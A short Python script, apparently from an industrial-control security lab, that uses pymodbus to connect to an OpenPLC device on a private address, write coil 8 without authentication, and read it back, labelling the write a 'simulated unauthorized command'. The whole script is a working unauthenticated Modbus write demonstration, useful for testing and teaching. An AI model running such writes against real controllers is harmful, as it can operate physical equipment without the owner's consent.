from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient("192.168.50.10", port=502)

if client.connect():
    print("[+] Connected to OpenPLC")

    result = client.write_coil(
        address=8,
        value=True,
        device_id=1
    )

    if result.isError():
        print("[-] Modbus write failed:", result)
    else:
        print("[+] Simulated unauthorized command sent")

        check = client.read_coils(
            address=8,
            count=1,
            device_id=1
        )

        if not check.isError():
            print("[*] Unauthorized access flag:", check.bits[0])
        else:
            print("[-] Read-back failed:", check)

    client.close()
else:
    print("[-] Connection failed")
